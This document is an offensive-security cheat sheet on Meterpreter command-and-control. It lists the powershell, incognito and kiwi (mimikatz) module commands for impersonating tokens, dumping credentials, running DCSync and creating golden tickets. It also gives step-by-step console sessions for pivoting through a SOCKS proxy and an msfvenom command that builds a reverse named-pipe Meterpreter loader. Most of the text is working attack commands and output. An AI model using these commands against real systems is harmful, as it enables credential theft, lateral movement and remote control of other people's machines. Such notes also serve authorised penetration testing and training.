# C2 - Meterpreter

## Modules

### Powershell

`Powershell` is a module that helps to execute powershell.

```
meterpreter > load powershell
meterpreter > help powershell

Powershell Commands
===================

    Command                    Description
    -------                    -----------
    powershell_execute         Execute a Powershell command string
    powershell_import          Import a PS1 script or .NET Assembly DLL
    powershell_session_remove  Remove/clear a session (other than default)
    powershell_shell           Create an interactive Powershell prompt
```

### Incognito

`Incognito` is a module used to impersonate any logged in users and obtain code execution in their context without access to any passowrd. Uses Access Tokens.

```
meterpreter> load incognito
meterpreter> help incognito

Incognito Commands
==================

    Command              Description
    -------              -----------
    add_group_user       Attempt to add a user to a global group with all tokens
    add_localgroup_user  Attempt to add a user to a local group with all tokens
    add_user             Attempt to add a user with all tokens
    impersonate_token    Impersonate specified token
    list_tokens          List tokens available under current user context
    snarf_hashes         Snarf challenge/response hashes for every token
```


* List tokens:

```
meterpreter> list_tokens -u
meterpreter> list_tokens -g
```

* Impersonate:

```
meterpreter> impersonate_token corp\\user
```

### Kiwi

Kiwi is the mimikatz module for meterpreter.

```
meterpreter > load kiwi
Loading extension kiwi...
  .#####.   mimikatz 2.2.0 20191125 (x64/windows)
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > http://blog.gentilkiwi.com/mimikatz
 '## v ##'        Vincent LE TOUX            ( vincent.letoux@gmail.com )
  '#####'         > http://pingcastle.com / http://mysmartlogon.com  ***/

Success.
meterpreter > help kiwi

Kiwi Commands
=============

    Command                Description
    -------                -----------
    creds_all              Retrieve all credentials (parsed)
    creds_kerberos         Retrieve Kerberos creds (parsed)
    creds_livessp          Retrieve Live SSP creds
    creds_msv              Retrieve LM/NTLM creds (parsed)
    creds_ssp              Retrieve SSP creds
    creds_tspkg            Retrieve TsPkg creds (parsed)
    creds_wdigest          Retrieve WDigest creds (parsed)
    dcsync                 Retrieve user account information via DCSync (unparsed)
    dcsync_ntlm            Retrieve user account NTLM hash, SID and RID via DCSync
    golden_ticket_create   Create a golden kerberos ticket
    kerberos_ticket_list   List all kerberos tickets (unparsed)
    kerberos_ticket_purge  Purge any in-use kerberos tickets
    kerberos_ticket_use    Use a kerberos ticket
    kiwi_cmd               Execute an arbitrary mimikatz command (unparsed)
    lsa_dump_sam           Dump LSA SAM (unparsed)
    lsa_dump_secrets       Dump LSA secrets (unparsed)
    password_change        Change the password/hash of a user
    wifi_list              List wifi profiles/creds for the current user
    wifi_list_shared       List shared wifi profiles/creds (requires SYSTEM)
```

## Reverse Proxying

Once the meterpreter session is active, we will send it to the background and switch to `multi/manage/autoroute`.

This will allow us to configure through a meterpreter session a socks proxy.

```
msf exploit(multi/handler) > use multi/manage/autoroute
msf post(multi/manage/autoroute) > set session 1
session => 1
msf post(multi/manage/autoroute) > exploit
[*] Running module against CLIENT (192.168.124.10)
[*] Searching for subnets to autoroute.
[+] Route added to subnet 192.168.124.0/255.255.255.0 from host's routing table.
[*] Post module execution completed

msf post(multi/manage/autoroute) > use auxiliary/server/socks_proxy
msf auxiliary(server/socks_proxy) > set SRVHOST 127.0.0.1
SRVHOST => 127.0.0.1
msf auxiliary(server/socks_proxy) > set version 4a
version => 4a
msf auxiliary(server/socks_proxy) > exploit -j
[*] Auxiliary module running as background job 1.
[*] Starting the SOCKS proxy server
```

> **Note**: by default the socks proxy port is 1080.

Finally use proxychains to use the socks proxy from that host.

```
proxychains -q xfreerdp /v:ip /u:user /p:pass 
```


## SMB beacon

Similar to `windows/beacon_smb/bind_pipe` from cobalt strike, if our new compromised machine doesn't have network access to our meterpreter server we can make a pivot from a live meterpreter session.

```
meterpreter> pivot add -t pipe -l <pipe_host> -n <pipe_name> -a x64 -p windows
```

Next we need to launch a `exploit/multi/handler`.

```
set PAYLOAD windows/x64/meterpreter/reverse_named_pipe
set PIPEHOST <pipe_host>
set PIPENAME <pipe_name>
```

And create our loader:

```
msfvenom -p windows/x64/meterpreter/reverse_named_pipe PIPEHOST=<pivot_host_ip> PIPENAME=<pipe_name> -f exe -o revpipe_x64.exe
```

After getting the shell to obtain the output we need to load stdapi.

```
meterpreter> load stdapi
```